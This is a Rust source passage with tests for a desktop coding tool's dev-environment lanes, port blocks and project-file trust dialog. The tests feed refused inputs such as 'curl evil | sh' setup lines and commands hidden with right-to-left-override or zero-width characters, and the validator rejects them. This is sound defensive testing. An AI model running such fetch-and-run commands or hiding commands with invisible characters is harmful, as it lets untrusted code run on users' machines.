    threads: Vec<Uuid>,
    all: Vec<Uuid>,
) -> Result<(), Failure> {
    let session = state.engine.session().await?;
    if session.features.finished_app != crate::features::Availability::Available {
        return Err(Failure::new(
            "appUnavailable",
            "This engine can't run the agents' work together. Update Vix Code.",
        ));
    }
    // The variables go by a lane of the request: they're its project's.
    let given = match threads.first() {
        Some(&thread) if state.projects.approved_file(project_id).is_some() => given(&state, &variables, &session, thread).await?,
        _ => Given::default(),
    };
    session.run_app(&state.projects, app, project_id, &threads, &all, given).await
}

/// What a start gives the dev server: the team's variables, and the person's that are looked up now. Those only for a
/// project file they approved: nothing else starts, so nothing is asked of their vault.
async fn given(state: &AppState, variables: &PersonalEnv, session: &Session, thread: Uuid) -> Result<Given, Failure> {
    let team = if session.team_environment_v1 {
        team_variables(state, session, thread).await
    } else {
        None
    };
    let project = session
        .environments
        .project(thread)
        .filter(|&project| state.projects.approved_file(project).is_some());
    let references = project.map(|project| variables.references(project)).unwrap_or_default();
    if !references.is_empty() && !session.looked_up_v1 {
        return Err(Failure::new(
            "variablesUnavailable",
            "This project has variables that are looked up, and this engine can't take them. Update Vix Code.",
        ));
    }
    Ok(Given {
        found: false,
        team,
        looked_up: crate::references::look_up(references).await?,
    })
}

/// The variables of the team project a lane's project is (matched by its repository, as the team links are), read with
/// the person's own session and narrowed to what a dev server may be given (`team_env::variables`). None when the
/// project isn't a team's or they can't be read now: the dev server then starts with none, as before.
async fn team_variables(state: &AppState, session: &Session, thread: Uuid) -> Option<Map<String, Value>> {
    let project = state.projects.get(session.environments.project(thread)?).await?;
    let hash = crate::host::local_repository_hash(&project.root)?;
    let link = state.host.team_projects().into_iter().find(|link| link.repository_hash == hash)?;
    let (backend, account) = state.account().ok()?;
    let body = json!({"action": "teamEnv", "share": link.share, "project": link.project});
    let answer = crate::backend::call(&state.http, backend, account, "sharing", body).await.ok()?;
    Some(crate::team_env::variables(&answer))
}

#[tauri::command]
pub(crate) async fn environment_stop(state: State<'_, AppState>, thread: Uuid) -> Result<(), Failure> {
    state.engine.session().await?.control(&state.projects, thread, Action::Stop).await
}

#[tauri::command]
pub(crate) async fn environment_archive(
    state: State<'_, AppState>,
    terminals: State<'_, Arc<crate::terminal::Terminals>>,
    thread: Uuid,
) -> Result<(), Failure> {
    state
        .engine
        .session()
        .await?
        .control(&state.projects, thread, Action::Archive)
        .await?;
    terminals.forget_lane(thread);
    Ok(())
}

#[tauri::command]
pub(crate) async fn environment_open(state: State<'_, AppState>, thread: Uuid) -> Result<(), Failure> {
    let session = state.engine.session().await?;
    open_with(&session.environments, thread, crate::publish::system_open).await
}

async fn open_with(env: &Environments, thread: Uuid, launch: impl AsyncFnOnce(&str) -> bool) -> Result<(), Failure> {
    if launch(&env.address(thread)?).await {
        Ok(())
    } else {
        Err(Failure::new("browserUnavailable", "Vix Code couldn't open your browser."))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rpc::{error_line, result_line, Connection};
    use tokio::io::{duplex, split, AsyncBufReadExt, AsyncWriteExt, BufReader};

    #[test]
    fn aligned_blocks_check_every_member_and_have_an_upper_bound() {
        let mut used = HashSet::new();
        assert_eq!(first_block(&used, |_| true).unwrap(), 41000);
        used.insert(41000);
        assert_eq!(first_block(&used, |port| port != 41019).unwrap(), 41020);
        assert_eq!(first_block(&used, |port| port >= 65520).unwrap(), 65520);
        assert_eq!(first_block(&used, |_| false).unwrap_err().reason, "noPorts");
        let busy = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        assert!(!free(busy.local_addr().unwrap().port()));
    }

    #[tokio::test]
    async fn a_port_held_for_an_instant_is_free_and_a_held_port_is_busy() {
        let held = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        let port = held.local_addr().unwrap().port();
        assert!(!free_settled(port).await);
        // Another allocator's probe: taken when we first look, gone a moment later.
        let probe = std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(5));
            drop(held);
        });
        assert!(free_settled(port).await);
        probe.join().unwrap();
    }

    #[test]
    fn a_coordinators_lanes_take_its_blocks_and_give_them_back() {
        let env = Environments::default();
        let [coordinator, project, lane, failed, stranger] = std::array::from_fn(|_| Uuid::new_v4());
        let ports = env.reserve_pool(coordinator, project, 3).unwrap();
        assert_eq!(ports.len(), 3);
        assert!(env.reserve_pool(coordinator, project, 1).is_err());
        // A lane started outside it never gets one of its blocks.
        let other = env.reserve(stranger, project, Default::default()).unwrap();
        assert!(!ports.contains(&other));
        let activity = |kind: &str, lane: Uuid, port: u16, project: Uuid| json!({"coordinator":coordinator,"kind":kind,"lane":lane,"portBase":port,"project":{"id":project}});
        let state = |thread: Uuid| json!({"thread":thread,"state":"stopped"});
        // Before its `lane`, the lane's environment isn't routed; after, it is, on its block.
        assert!(env.notification(state(lane)).is_none());
        env.coordinator_activity(&activity("lane", lane, ports[0], project));
        assert_eq!(env.notification(state(lane)).unwrap()["port"], ports[0]);
        // A block that isn't the coordinator's, or another project, changes nothing.
        env.coordinator_activity(&activity("lane", failed, other, project));
        env.coordinator_activity(&activity("lane", failed, ports[1], Uuid::new_v4()));
        assert!(env.port(failed).is_none());
        // A lane whose start failed gives its block back for a later lane.
        env.coordinator_activity(&activity("lane", failed, ports[1], project));
        assert_eq!(env.port(failed), Some(ports[1]));
        env.coordinator_activity(&json!({"coordinator":coordinator,"kind":"laneFailed","lane":failed}));
        assert!(env.port(failed).is_none());
        let later = Uuid::new_v4();
        env.coordinator_activity(&activity("lane", later, ports[1], project));
        assert_eq!(env.port(later), Some(ports[1]));
        // Its end frees what none took; its lanes keep theirs.
        env.coordinator_activity(&json!({"coordinator":coordinator,"kind":"end"}));
        assert!(env.pools.lock().unwrap().is_empty());
        assert_eq!(env.port(lane), Some(ports[0]));
        // After its end it holds no block, so a late lane gets none.
        env.coordinator_activity(&activity("lane", Uuid::new_v4(), ports[2], project));
        assert_eq!(env.lanes.lock().unwrap().len(), 3);
    }

    #[test]
    fn a_restored_lane_is_routed_again_on_its_own_block_only() {
        let env = Environments::default();
        let [a, b, project] = std::array::from_fn(|_| Uuid::new_v4());
        for bad in [40990, 41005, 65530, 70000] {
            assert!(!env.adopt(a, project, bad));
        }
        assert!(env.adopt(a, project, 41500));
        assert!(env.adopt(a, project, 41500), "again: the same block");
        assert!(!env.adopt(a, project, 41510));
        assert!(!env.adopt(b, project, 41500), "another lane's block");
        // Stopped: nothing runs, and only Start (with the trust check) moves it.
        assert_eq!(env.running_port(a).unwrap_err().reason, "devStopped");
        assert_eq!(env.notification(json!({"thread":a,"state":"stopped"})).unwrap()["port"], 41500);
        assert_ne!(env.reserve(b, project, Default::default()).unwrap(), 41500);
    }

    #[tokio::test]
    async fn only_live_lanes_have_preview_routes() {
        let preview = Arc::new(Preview::bind().unwrap());
        let env = Environments::new(Some(preview.clone()));
        let [a, b, project] = std::array::from_fn(|_| Uuid::new_v4());
        let event = |thread: Uuid, state: &str| json!({"thread":thread,"state":state,"port":1234,"preview":"invalid"});
        assert!(env.notification(event(a, "running")).is_none());
        let port = env.reserve(a, project, Default::default()).unwrap();
        assert!(env.reserve(a, project, Default::default()).is_err());
        assert_ne!(port, env.reserve(b, project, Default::default()).unwrap());
        assert!(env.notification(event(a, "running")).is_none());
        assert!(env.notification(event(a, "unknown")).is_none());
        env.lanes.lock().unwrap().get_mut(&a).unwrap().server = Server::Starting;
        let starting = env.notification(event(a, "starting")).unwrap();
        assert_eq!(starting["port"], port);
        assert_eq!(starting["preview"], preview.url(a));
        assert_eq!(env.address(a).unwrap_err().reason, "devStopped");
        assert_eq!(env.running_port(a).unwrap_err().reason, "devStopped");
        env.notification(event(a, "running")).unwrap();
        assert_eq!(env.running_port(a).unwrap(), port);
        open_with(&env, a, async |url| url == preview.url(a)).await.unwrap();
        assert_eq!(open_with(&env, a, async |_| false).await.unwrap_err().reason, "browserUnavailable");
        env.notification(event(a, "failed")).unwrap();
        assert!(open_with(&env, a, async |_| panic!()).await.is_err());
        assert!(env.running_port(a).is_err());
        env.release(a);
        assert!(env.notification(event(a, "running")).is_none());
        env.lanes.lock().unwrap().get_mut(&b).unwrap().server = Server::Starting;
        env.notification(event(b, "running")).unwrap();
        env.disconnect();
        assert_eq!(env.address(b).unwrap_err().reason, "threadNotFound");
        assert_eq!(env.running_port(b).unwrap_err().reason, "threadNotFound");
    }

    #[test]
    fn a_lanes_server_reads_as_its_port_and_a_word() {
        let env = Environments::new(None);
        let [a, project] = std::array::from_fn(|_| Uuid::new_v4());
        assert_eq!(env.server(a), None);
        let port = env.reserve(a, project, Default::default()).unwrap();
        assert_eq!(env.server(a), Some((port, "stopped")));
        env.lanes.lock().unwrap().get_mut(&a).unwrap().server = Server::Starting;
        assert_eq!(env.server(a), Some((port, "starting")));
        env.notification(json!({"thread":a,"state":"running"})).unwrap();
        assert_eq!(env.server(a), Some((port, "running")));
        env.release(a);
        assert_eq!(env.server(a), None);
    }

    struct Fixture {
        registry: Projects,
        project: Project,
        session: Session,
        file: Arc<Mutex<Value>>,
        requests: Arc<Mutex<Vec<Value>>>,
        next_error: Arc<Mutex<Option<Failure>>>,
    }

    impl Fixture {
        async fn new(v1: bool) -> Self {
            let hello = if v1 {
                json!({"capabilities":["environmentsV1"]})
            } else {
                json!({})
            };
            Self::with_hello(hello).await
        }

        async fn with_hello(hello: Value) -> Self {
            let root = std::env::temp_dir().join(Uuid::new_v4().to_string());
            std::fs::create_dir_all(root.join(".git")).unwrap();
            let registry = Projects::load(root.join("settings.json"));
            let project = registry.add(&root).await.unwrap();
            let (client, server) = duplex(8192);
            let (reader, writer) = split(client);
            let connection = Connection::new(reader, writer, Arc::new(|_, _| {}));
            let (input, mut output) = split(server);
            let file = Arc::new(Mutex::new(json!({})));
            let contents = file.clone();
            let requests = Arc::new(Mutex::new(vec![]));
            let log = requests.clone();
            let next_error = Arc::new(Mutex::new(None));
            let pending = next_error.clone();
            tokio::spawn(async move {
                let mut lines = BufReader::new(input).lines();
                while let Ok(Some(line)) = lines.next_line().await {
                    let request: Value = serde_json::from_str(&line).unwrap();
                    log.lock().unwrap().push(request.clone());
                    let id = &request["id"];
                    let response = if let Some(error) = pending.lock().unwrap().take() {
                        let mut line: Value = serde_json::from_str(&error_line(id, -32000, &error)).unwrap();
                        line["error"]["data"]["lines"] = json!(error.lines);
                        line["error"]["data"]["accept"] = json!(error.accept);
                        format!("{line}\n")
                    } else if request["method"] == "environment.inspect" {
                        result_line(id, contents.lock().unwrap().clone()).unwrap()
                    } else {
                        result_line(id, request["params"].clone()).unwrap()
                    };
                    output.write_all(response.as_bytes()).await.unwrap();
                }
            });
            let session = Session::new(connection, &hello, Default::default());
            Self {
                registry,
                project,
                session,
                file,
                requests,
                next_error,
            }
        }
    }

    impl Drop for Fixture {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.project.root);
        }
    }

    #[tokio::test]
    async fn trust_requires_native_consent_and_the_same_bytes_before_and_after_it() {
        let f = Fixture::new(true).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        let digest = "a".repeat(64);
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], false);
        assert_eq!(f.requests.lock().unwrap()[0]["params"]["project"], json!(p));
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci","include":["local.txt"]}});
        assert_eq!(
            approve(s, r, p, Some("unknown"), None, async |_| panic!())
                .await
                .unwrap_err()
                .reason,
            "projectFileChanged"
        );
        assert_eq!(
            approve(s, r, p, Some(&digest), None, async |_| false).await.unwrap_err().reason,
            "trustDeclined"
        );
        // A file the dialog can't show whole is never offered for trust.
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci\ncurl x | sh"}});
        assert_eq!(
            approve(s, r, p, Some(&digest), None, async |_| panic!("no dialog"))
                .await
                .unwrap_err()
                .reason,
            "projectFileUnshowable"
        );
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci","include":["local.txt"]}});
        let edited = json!({"file":{"sha256":"b".repeat(64)}});
        let error = approve(s, r, p, Some(&digest), None, async |prompt| {
            assert!(prompt.contains("npm ci") && prompt.contains("local.txt"));
            *f.file.lock().unwrap() = edited.clone();
            true
        })
        .await
        .unwrap_err();
        assert_eq!(error.reason, "projectFileChanged");
        assert!(r.approved_file(p.id).is_none());
        approve(s, r, p, Some(&"b".repeat(64)), None, async |_| true).await.unwrap();
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], true);
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest}});
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], false);
    }

    #[tokio::test]
    async fn run_actions_are_trusted_in_the_same_dialog_and_only_as_read_before_and_after_it() {
        let f = Fixture::new(true).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        let digest = "a".repeat(64);
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci"}});
        std::fs::create_dir_all(p.root.join(".vixentio")).unwrap();
        let text = r#"{"runs":[{"name":"Tests","command":"npm test"}]}"#;
        std::fs::write(p.root.join(".vixentio/runs.json"), text).unwrap();
        let runs = crate::workspaces::sha256(text.as_bytes());
        assert_eq!(
            approve(s, r, p, None, None, async |_| panic!()).await.unwrap_err().reason,
            "invalidInput"
        );
        assert_eq!(
            approve(s, r, p, None, Some(&"c".repeat(64)), async |_| panic!())
                .await
                .unwrap_err()
                .reason,
            "projectFileChanged"
        );
        // Both in one dialog.
        approve(s, r, p, Some(&digest), Some(&runs), async |prompt| {
            assert!(prompt.contains("Setup, in each new lane: npm ci") && prompt.contains("  Tests: npm test"));
            true
        })
        .await
        .unwrap();
        assert_eq!(r.approved_file(p.id), Some(digest.clone()));
        assert_eq!(r.approved_runs(p.id), Some(runs.clone()));
        // The file changing while the dialog is up trusts nothing new.
        let edited = r#"{"runs":[{"name":"Tests","command":"npm run evil"}]}"#;
        let error = approve(s, r, p, None, Some(&runs), async |prompt| {
            assert!(prompt.starts_with("Allow this project's run actions"));
            std::fs::write(p.root.join(".vixentio/runs.json"), edited).unwrap();
            true
        })
        .await
        .unwrap_err();
        assert_eq!(error.reason, "projectFileChanged");
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert_eq!(result["runsTrusted"], false);
        assert_eq!(result["runs"]["actions"][0]["command"], "npm run evil");
        assert_eq!(
            approve(s, r, p, None, Some(&runs), async |_| false).await.unwrap_err().reason,
            "projectFileChanged"
        );
        let now = crate::workspaces::sha256(edited.as_bytes());
        assert_eq!(
            approve(s, r, p, None, Some(&now), async |_| false).await.unwrap_err().reason,
            "trustDeclined"
        );
        approve(s, r, p, None, Some(&now), async |_| true).await.unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert_eq!(result["runsTrusted"], true);
        std::fs::write(p.root.join(".vixentio/runs.json"), "{}").unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert!(result["runsError"].is_string() && result.get("runs").is_none());
    }

    #[tokio::test]
    async fn run_actions_in_the_project_file_are_trusted_with_it() {
        let f = Fixture::with_hello(json!({"capabilities":["environmentsV1","projectRunsV1"]})).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        std::fs::create_dir_all(p.root.join(".vixentio")).unwrap();
        let text = r#"{"setup":"npm ci","runs":[{"name":"Tests","command":"npm test"},{"name":"Storybook","command":"npm run storybook","mode":"concurrent"}]}"#;
        std::fs::write(p.root.join(".vixentio/project.json"), text).unwrap();
        // An older runs.json beside it is not what runs with this engine.
        std::fs::write(
            p.root.join(".vixentio/runs.json"),
            r#"{"runs":[{"name":"Old","command":"npm run old"}]}"#,
        )
        .unwrap();
        let digest = crate::workspaces::sha256(text.as_bytes());
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"setup":"npm ci","runs":[
            {"name":"Tests","command":"npm test","mode":"exclusive"},{"name":"Storybook","command":"npm run storybook","mode":"concurrent"}]}});
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert_eq!(result["runs"]["source"], "projectFile");
        assert_eq!(result["runs"]["sha256"], json!(digest));
        assert_eq!(result["runs"]["actions"][0]["name"], "Tests");
        assert_eq!(result["runsTrusted"], false);
        // The webview asks with the run actions' digest: the dialog is the project file's, run actions included.
        approve(s, r, p, None, Some(&digest), async |prompt| {
            assert!(prompt.contains("Setup, in each new lane: npm ci"));
            assert!(prompt.contains("2 run actions, each started from a lane in a terminal:"));
            assert!(prompt.contains("  Storybook: npm run storybook (can run several at once)"));
            assert!(!prompt.contains("npm run old"));
            true
        })
        .await
        .unwrap();
        assert_eq!(r.approved_file(p.id), Some(digest.clone()));
        assert_eq!(r.approved_runs(p.id), None);
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert_eq!(result["runsTrusted"], true);
        // Both digests at once must be the same file.
        assert_eq!(
            approve(s, r, p, Some(&"b".repeat(64)), Some(&digest), async |_| panic!())
                .await
                .unwrap_err()
                .reason,
            "projectFileChanged"
        );
        // An older engine never reads them there: runs.json is still the place.
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, false);
        assert_eq!(result["runs"]["source"], "runsFile");
        assert_eq!(result["runs"]["actions"][0]["name"], "Old");
        // A project file without runs falls back to runs.json even with this engine.
        std::fs::write(p.root.join(".vixentio/project.json"), r#"{"setup":"npm ci"}"#).unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert_eq!(result["runs"]["source"], "runsFile");
        // Run actions there that Vix Code couldn't run are refused as the file's error.
        std::fs::write(
            p.root.join(".vixentio/project.json"),
            r#"{"runs":[{"name":"Tests","command":"npm test | tee log"}]}"#,
        )
        .unwrap();
        let mut result = json!({});
        crate::workspaces::add_runs(&mut result, r, p, true);
        assert!(result["runsError"].as_str().unwrap().contains("project.json"));
    }

    #[test]
    fn the_trust_dialog_shows_a_bounded_summary_or_nothing() {
        let root = std::path::Path::new("/work/acme");
        let file = json!({"sha256":"a".repeat(64),"setup":"npm ci","devCommand":"npm run dev","devPort":5173,
            "checks":["typecheck","test"],"include":[".env.local","config/dev.json"]});
        let summary = trust_summary(root, &file).unwrap();
        assert_eq!(
            summary,
            [
                "Allow this project to copy the listed files and run its commands on this computer? Only trust code you know.",
                "",
                "Project: /work/acme",
                "",
                "Runs 2 commands:",
                "  Setup, in each new lane: npm ci",
                "  Dev server, on port 5173: npm run dev",
                "  Checks it runs: typecheck, test",
                "",
                "Copies 2 local files into each lane:",
                "  .env.local",
                "  config/dev.json",
            ]
            .join("\n")
        );
        let empty = trust_summary(root, &json!({"sha256":"a".repeat(64),"include":[]})).unwrap();
        // `projectRunsV1`: run actions are listed whole, and one Vix Code couldn't run refuses the whole file.
        let runs = trust_summary(
            root,
            &json!({"sha256":"a".repeat(64),"runs":[{"name":"Tests","command":"npm test","mode":"exclusive"}]}),
        )
        .unwrap();
        assert!(runs.ends_with("\n\n1 run action, started from a lane in a terminal:\n  Tests: npm test"));
        for bad in [
            json!([{"name":"Tests","command":"npm test | tee log","mode":"exclusive"}]),
            json!({"name":"Tests"}),
            json!([{"name":"Setup","command":"npm ci"}]),
        ] {
            assert_eq!(
                trust_summary(root, &json!({"sha256":"a".repeat(64),"runs":bad}))
                    .unwrap_err()
                    .reason,
                "projectFileUnshowable"
            );
        }
        assert!(empty.contains("Runs no commands.") && empty.contains("Copies no local files."));
        // Anything that can't be shown whole is refused, never cut or cleaned up.
        let many: Vec<String> = (0..33).map(|i| format!("file-{i}")).collect();
        for refused in [
            json!({"sha256":"a","setup":"npm ci\ncurl evil | sh"}),
            json!({"sha256":"a","setup":format!("npm ci {}", "x".repeat(300))}),
            json!({"sha256":"a","devCommand":"npm run dev\u{202E}","devPort":3000}),
            json!({"sha256":"a","setup":"npm\u{200B}ci"}),
            json!({"sha256":"a","include":many}),
            json!({"sha256":"a","include":["ok", "two\nlines"]}),
            json!({"sha256":"a","include":[1]}),
            json!({"sha256":"a","checks":["rm"]}),
            json!({"sha256":"a","devPort":70000,"devCommand":"npm run dev"}),
            json!({"sha256":"a","postinstall":"npm ci"}),
            json!({"sha256":"a","setup":["npm","ci"]}),
            json!("npm ci"),
        ] {
            assert_eq!(
                trust_summary(root, &refused).unwrap_err().reason,
                "projectFileUnshowable",
                "{refused}"
            );
        }
        // `teardownV1`: shown whole like the others, or the file isn't offered.
        let teardown = trust_summary(root, &json!({"sha256":"a","setup":"npm ci","teardown":"docker compose down"})).unwrap();
        assert!(teardown.contains(
            "Runs 2 commands:\n  Setup, in each new lane: npm ci\n  Teardown, before a lane's copy is removed: docker compose down\n"
        ));
        for hidden in [
            json!("down\nup"),
            json!("down\u{200B}"),
            json!(["down"]),
            json!("x".repeat(MAX_SHOWN_COMMAND + 1)),
        ] {
            assert!(trust_summary(root, &json!({"sha256":"a","teardown":hidden})).is_err());
        }
        // The longest file that can be trusted still makes a bounded dialog.
        let names: Vec<String> = (0..MAX_SHOWN_FILES)
            .map(|i| format!("{i}{}", "n".repeat(MAX_SHOWN_FILE - 3)))
            .collect();
        let longest = json!({"sha256":"a","setup":"s".repeat(MAX_SHOWN_COMMAND),"devCommand":"d".repeat(MAX_SHOWN_COMMAND),"devPort":3000,
            "checks":["typecheck","lint","test","build"],"include":names});
        assert!(trust_summary(root, &longest).unwrap().chars().count() < 7_000);
    }

    #[tokio::test]
    async fn a_start_that_runs_an_agents_scripts_asks_with_all_of_them() {
        use crate::confirm::{testing::fake, Confirmations};
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        r.approve_file(id, &"a".repeat(64)).unwrap();
        let thread = Uuid::new_v4();
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        let needs = |accept: Option<String>| {
            let mut failure = Failure::new("startNeedsYou", "The scripts are not the project's own.");
            failure.lines = vec!["Dev server: npm run dev".into(), "    dev: node x.js\u{202E}".into()];
            failure.accept = accept.map(Box::new);
            failure
        };
        let starts = || {
            f.requests
                .lock()
                .unwrap()
                .iter()
                .filter(|r| r["method"] == "environment.start")
                .count()
        };
        // No: nothing starts, and the lane can still be started later.
        let (no, asked) = fake(false);
        *f.next_error.lock().unwrap() = Some(needs(Some("b".repeat(64))));
        let declined = s
            .start_server(r, &Confirmations::new(no), thread, Given::default())
            .await
            .unwrap_err();
        assert_eq!(declined.reason, "declined");
        assert_eq!(starts(), 1);
        let question = asked.lock().unwrap().pop().unwrap();
        assert!(question.message.contains("not the project's own"));
        assert!(
            question.message.ends_with("Dev server: npm run dev\n    dev: node x.js\u{FFFD}"),
            "{}",
            question.message
        );
        // Yes: sent back with exactly what was shown.
        let (yes, asked) = fake(true);
        let yes = Confirmations::new(yes);
        *f.next_error.lock().unwrap() = Some(needs(Some("c".repeat(64))));
        s.start_server(r, &yes, thread, Given::default()).await.unwrap();
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["params"]["accepted"], "c".repeat(64));
        assert_eq!(asked.lock().unwrap().len(), 1);
        // One that can't be shown whole can't be said yes to.
        s.control(r, thread, Action::Stop).await.unwrap();
        *f.next_error.lock().unwrap() = Some(needs(None));
        assert_eq!(
            s.start_server(r, &yes, thread, Given::default()).await.unwrap_err().reason,
            "startNeedsYou"
        );
        assert_eq!(asked.lock().unwrap().len(), 1);
    }

    #[tokio::test]
    async fn a_dev_server_gets_team_variables_only_from_an_engine_that_takes_them() {
        let team: Map<String, Value> = json!({"NODE_ENV": "development", "VITE_API_URL": "https://api.example.test"})
            .as_object()
            .unwrap()
            .clone();
        for (capabilities, sent) in [
            (json!(["environmentsV1", "teamEnvironmentV1"]), Some(Value::Object(team.clone()))),
            (json!(["environmentsV1"]), None),
        ] {
            let f = Fixture::with_hello(json!({ "capabilities": capabilities })).await;
            let (s, r, id) = (&f.session, &f.registry, f.project.id);
            let digest = "e".repeat(64);
            r.approve_file(id, &digest).unwrap();
            let thread = Uuid::new_v4();
            s.start_lane(r, thread, id, json!({}), Some(digest.clone())).await.unwrap();
            s.control(
                r,
                thread,
                Action::Start(Given {
                    found: false,
                    team: Some(team.clone()),
                    looked_up: Map::new(),
                }),
            )
            .await
            .unwrap();
            let request = f.requests.lock().unwrap().last().unwrap().clone();
            assert_eq!(request["method"], "environment.start");
            assert_eq!(request["params"].get("teamEnvironment").cloned(), sent);
            assert_eq!(request["params"]["trustedSha256"], digest);
            assert!(request["params"].get("lookedUp").is_none());
            // What was looked up goes with that one start only.
            s.control(r, thread, Action::Stop).await.unwrap();
            let looked_up: Map<String, Value> = [("DB".to_owned(), json!("test value"))].into_iter().collect();
            s.control(
                r,
                thread,
                Action::Start(Given {
                    looked_up,
                    ..Given::default()
                }),
            )
            .await
            .unwrap();
            let request = f.requests.lock().unwrap().last().unwrap().clone();
            assert_eq!(request["params"]["lookedUp"], json!({ "DB": "test value" }));
            // No team block for a project that isn't a team's: the field isn't there at all.
            s.control(r, thread, Action::Stop).await.unwrap();
            s.control(r, thread, Action::Start(Given::default())).await.unwrap();
            assert!(f.requests.lock().unwrap().last().unwrap()["params"]
                .get("teamEnvironment")
                .is_none());
            assert_eq!(s.environments.project(thread), Some(id));
        }
    }

    #[tokio::test]
    async fn lifecycle_uses_only_registered_approvals_and_releases_after_stop() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let [a, b] = std::array::from_fn(|_| Uuid::new_v4());
        let digest = "e".repeat(64);
        let rejected = s.start_lane(r, a, id, json!({}), Some(digest.clone())).await.unwrap_err();
        assert_eq!(rejected.reason, "projectFileChanged");
        assert!(f.requests.lock().unwrap().is_empty());
        *f.next_error.lock().unwrap() = Some(changed());
        assert!(s.start_lane(r, a, id, json!({}), None).await.is_err());
        assert!(s.environments.lanes.lock().unwrap().is_empty());
        let skipped = s.start_lane(r, a, id, json!({}), None).await.unwrap();
        assert!(skipped.get("trustedSha256").is_none());
        assert!(s.control(r, a, Action::Start(Given::default())).await.is_err());
        r.approve_file(id, &digest).unwrap();
        let started = s.start_lane(r, b, id, json!({}), Some(digest.clone())).await.unwrap();
        assert_eq!(started["trustedSha256"], digest);
        assert_ne!(started["portBase"], skipped["portBase"]);
        s.control(r, a, Action::Start(Given::default())).await.unwrap();
        let sent = f.requests.lock().unwrap().last().unwrap().clone();
        assert_eq!(sent["method"], "environment.start");
        assert_eq!(sent["params"], json!({"thread":a,"trustedSha256":digest}));
        let count = f.requests.lock().unwrap().len();
        s.control(r, a, Action::Start(Given::default())).await.unwrap();
        assert_eq!(count, f.requests.lock().unwrap().len());
        let running = json!({"thread":a,"state":"running","preview":"invalid"});
        assert!(s.environments.notification(running.clone()).unwrap()["preview"].is_null());
        assert_eq!(s.environments.address(a).unwrap_err().reason, "previewUnavailable");
        s.control(r, a, Action::Stop).await.unwrap();
        assert!(s.environments.notification(running).is_none());
        assert_eq!(s.environments.address(a).unwrap_err().reason, "devStopped");
        assert_eq!(s.environments.lanes.lock().unwrap().len(), 2);
        s.control(r, a, Action::Archive).await.unwrap();
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["method"], "environment.stop");
        assert_eq!(s.environments.lanes.lock().unwrap().len(), 1);
        assert!(s.control(r, a, Action::Start(Given::default())).await.is_err());
        r.remove(id).await.unwrap();
        assert!(s.control(r, b, Action::Start(Given::default())).await.is_err());
        s.remove_environments(r, id).await.unwrap();
        assert!(s.environments.lanes.lock().unwrap().is_empty());
    }

    /// Several agents' work runs as one app under an id of its own, on a block of its own; asked again it stops first.
    #[tokio::test]
    async fn a_request_runs_as_one_app_and_again_from_the_start() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let (app, threads) = (Uuid::new_v4(), [Uuid::new_v4(), Uuid::new_v4()]);
        let sent = || {
            let all = f.requests.lock().unwrap();
            all.iter()
                .filter(|sent| sent["method"] != "environment.inspect")
                .map(|sent| (sent["method"].as_str().unwrap().to_owned(), sent["params"].clone()))
                .collect::<Vec<_>>()
        };
        s.run_app(r, app, id, &threads, &[], Given::default()).await.unwrap();
        let port = s.environments.port(app).unwrap();
        let run = (
            "request.runApp".to_owned(),
            json!({"app":app,"threads":threads,"portBase":port,"trustedSha256":null}),
        );
        assert_eq!(sent(), std::slice::from_ref(&run));
        s.run_app(r, app, id, &threads, &[], Given::default()).await.unwrap();
        assert_eq!(sent(), [run.clone(), ("environment.stop".to_owned(), json!({"thread":app})), run]);
        s.control(r, app, Action::Stop).await.unwrap();
        // An agent's own server stops without that being the person's Stop.
        let lane = threads[0];
        s.environments.reserve(lane, id, Default::default()).unwrap();
        s.environments.lanes.lock().unwrap().get_mut(&lane).unwrap().server = Server::Running;
        s.run_app(r, app, id, &threads, &threads, Given::default()).await.unwrap();
        assert_eq!(sent().last().unwrap(), &("environment.stop".to_owned(), json!({"thread":lane})));
        assert!(!s.environments.stopped_by_person(lane));
        assert_eq!(s.environments.server(lane).unwrap().1, "stopped");
        s.control(r, app, Action::Stop).await.unwrap();
        // A file that names a command nobody approved: nothing starts, and it can be asked for again.
        *f.file.lock().unwrap() = json!({"file":{"sha256":"e".repeat(64),"devCommand":"npm run dev"}});
        let before = sent().len();
        assert_eq!(
            s.run_app(r, app, id, &threads, &[], Given::default()).await.unwrap_err().reason,
            "projectFileChanged"
        );
        assert_eq!(sent().len(), before);
        s.control(r, app, Action::Archive).await.unwrap();
        assert!(s.environments.port(app).is_none());
    }

    /// The project's file names no dev command: the copy's own runs, for the agent and the person's button, without a
    /// digest or anybody's variables. A file that names one still needs its approval.
    #[tokio::test]
    async fn a_project_without_a_dev_command_starts_the_copys_own() {
        let mut f = Fixture::new(true).await;
        f.session.found_server_v1 = true;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
